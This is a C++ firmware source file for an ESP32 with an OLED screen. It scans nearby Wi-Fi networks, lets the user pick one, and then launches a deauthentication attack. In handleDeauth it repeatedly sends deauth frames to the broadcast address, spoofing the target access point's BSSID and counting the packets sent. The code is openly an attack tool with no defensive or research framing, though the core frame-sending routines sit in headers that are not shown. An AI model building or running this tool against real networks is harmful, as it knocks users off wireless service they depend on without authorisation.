#include "attacks.h"
#include "deauth.h"
#include "esp_wifi.h"
#include "definitions.h"
#include "types.h"
#include "config.h"

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, -1);

UIState uiState = STATE_DASHBOARD;
uint8_t selected = 0;

std::vector<MenuItem> menu;
std::vector<AP> aps;

bool attack_active = false;
static uint8_t attack_target = 0;
static uint32_t deauth_packets = 0;
static uint32_t last_deauth = 0;
static int current_channel = 1;

#define DEAUTH_INTERVAL 90

static bool scanning = false;
static bool scanCollected = false;

static uint32_t animTimer = 0;
static uint8_t animFrame = 0;
static const char spinner[4] = {'|', '/', '-', '\\'};

static bool hs_active = false;
static uint32_t hs_start_time = 0;
static String fitText(const String &s, uint8_t max)
{
    return (s.length() <= max) ? s : s.substring(0, max - 2) + "..";
}

void ui_init()
{
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextWrap(false);
    display.display();
}

static void drawHeader(const String &t)
{
    display.fillRect(0, 0, SCREEN_WIDTH, HEADER_H, SSD1306_WHITE);
    display.setTextColor(SSD1306_BLACK);
    display.setCursor(PADDING, 1);
    display.print(t);
}

static void drawFooter(const String &t)
{
    display.fillRect(0, SCREEN_HEIGHT - FOOTER_H, SCREEN_WIDTH, FOOTER_H, SSD1306_BLACK);
    display.setTextColor(SSD1306_WHITE);
    display.setCursor(PADDING, SCREEN_HEIGHT - FOOTER_H + 1);
    display.print(t);
}

static void drawHighlight(int y)
{
    display.fillRect(0, y, SCREEN_WIDTH, LINE_H, SSD1306_WHITE);
}

static void startScan()
{
    aps.clear();
    selected = 0;
    scanCollected = false;

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(true);
    delay(200);

    WiFi.scanDelete();
    WiFi.scanNetworks(true);

    scanning = true;
    animTimer = millis();
    animFrame = 0;
    scanning = true;
    scanCollected = false;
    aps.clear();
    selected = 0;
}

static void collectScan()
{
    int n = WiFi.scanComplete();
    if (n < 0)
        return;

    for (int i = 0; i < n; i++)
    {
        AP ap;
        ap.ssid = WiFi.SSID(i);
        ap.ch = WiFi.channel(i);
        ap.rssi = WiFi.RSSI(i);
        memcpy(ap.bssid, WiFi.BSSID(i), 6);
        aps.push_back(ap);
    }

    WiFi.scanDelete();
    scanning = false;
}

void actionDeauthScan()
{
    uiState = STATE_SCAN;
    startScan();
}

void drawDashboard()
{
    drawHeader("Dashboard");

    for (uint8_t i = 0; i < menu.size(); i++)
    {
        int y = HEADER_H + i * LINE_H;

        if (i == selected)
        {
            drawHighlight(y);
            display.setTextColor(SSD1306_BLACK);
            display.setCursor(PADDING, y + 1);
            display.print("> ");
        }
        else
        {
            display.setTextColor(SSD1306_WHITE);
            display.setCursor(PADDING + 8, y + 1);
        }
        display.print(menu[i].label);
    }

    drawFooter("OK Select");
}

void drawScan()
{
    drawHeader("WiFi Scan");
    display.setTextColor(SSD1306_WHITE);

    if (scanning)
    {
        if (millis() - animTimer > 120)
        {
            animFrame = (animFrame + 1) % 4;
            animTimer = millis();
        }

        display.setCursor(40, 28);
        display.print("Scanning ");
        display.print(spinner[animFrame]);

        if (!scanCollected)
        {
            int n = WiFi.scanComplete();
            if (n >= 0)
            {
                for (int i = 0; i < n; i++)
                {
                    AP ap;
                    ap.ssid = WiFi.SSID(i);
                    ap.ch = WiFi.channel(i);
                    ap.rssi = WiFi.RSSI(i);
                    memcpy(ap.bssid, WiFi.BSSID(i), 6);
                    aps.push_back(ap);
                }

                WiFi.scanDelete();
                scanCollected = true;
                scanning = false;
            }
        }

        drawFooter("Wait...");
        return;
    }

    uint8_t visible = (SCREEN_HEIGHT - HEADER_H - FOOTER_H) / LINE_H;
    uint8_t start = (selected >= visible) ? selected - visible + 1 : 0;

    for (uint8_t i = 0; i < visible && i + start < aps.size(); i++)
    {
        uint8_t idx = i + start;
        int y = HEADER_H + i * LINE_H;

        if (idx == selected)
        {
            drawHighlight(y);
            display.setTextColor(SSD1306_BLACK);
            display.setCursor(PADDING, y + 1);
            display.print("> ");
        }
        else
        {
            display.setTextColor(SSD1306_WHITE);
            display.setCursor(PADDING + 8, y + 1);
        }

        display.print(fitText(aps[idx].ssid, 16));
    }

    drawFooter("OK Select");
}

void drawDeauth()
{
    drawHeader("Deauth");

    if (aps.empty())
    {
        display.setTextColor(SSD1306_WHITE);
        display.setCursor(PADDING, HEADER_H + 14);
        display.print("No target");
        drawFooter("OK Back");
        return;
    }

    display.setTextColor(SSD1306_WHITE);


    display.setCursor(PADDING, HEADER_H + 2);
    display.printf("CH:%d", current_channel);

    char pktBuf[20];
    snprintf(pktBuf, sizeof(pktBuf), "PKT:%lu", deauth_packets);
    int pktWidth = strlen(pktBuf) * 6;
    int pktX = (SCREEN_WIDTH - pktWidth) / 2;
    display.setCursor(pktX, HEADER_H + 2);
    display.print(pktBuf);

    String ssid = fitText(aps[attack_target].ssid, 10);
    int ssidWidth = ssid.length() * 6;
    int ssidX = SCREEN_WIDTH - ssidWidth - PADDING;
    display.setCursor(ssidX, HEADER_H + 2);
    display.print(ssid);

    if (attack_active)
    {
        if (millis() - animTimer > 120)
        {
            animFrame = (animFrame + 1) % 4;
            animTimer = millis();
        }

        display.setCursor((SCREEN_WIDTH / 2) - 3, SCREEN_HEIGHT - FOOTER_H - 10);
        display.print(spinner[animFrame]);
    }

    drawFooter("OK Stop");
}

void handleInput()
{
    if (digitalRead(BTN_UP) == LOW && selected > 0)
    {
        selected--;
        delay(140);
    }

    if (digitalRead(BTN_DOWN) == LOW)
    {
        if ((uiState == STATE_DASHBOARD && selected < menu.size() - 1))
            selected++;
        delay(140);
    }

    if (digitalRead(BTN_OK) == LOW)
    {
        switch (uiState)
        {
        case STATE_DASHBOARD:
            menu[selected].action();
            break;

        case STATE_SCAN:
            if (aps.empty())
                break;

            attack_target = selected;
            current_channel = aps[selected].ch;
            esp_wifi_set_channel(current_channel, WIFI_SECOND_CHAN_NONE);
            start_deauth(selected, DEAUTH_TYPE_SINGLE, 7);
            attack_active = true;
            deauth_packets = 0;
            uiState = STATE_DEAUTH;
            break;

        case STATE_DEAUTH:
            stop_deauth();
            attack_active = false;
            uiState = STATE_DASHBOARD;
            selected = 0;
            break;
        }
        delay(250);
    }
}

void handleDeauth()
{
    if (attack_active && uiState == STATE_DEAUTH)
    {
        if (millis() - last_deauth >= DEAUTH_INTERVAL)
        {
            send_deauth_continuous_frames(
                (uint8_t *)"\xFF\xFF\xFF\xFF\xFF\xFF",
                aps[attack_target].bssid,
                aps[attack_target].bssid);

            deauth_packets++;
            last_deauth = millis();
        }
    }

}
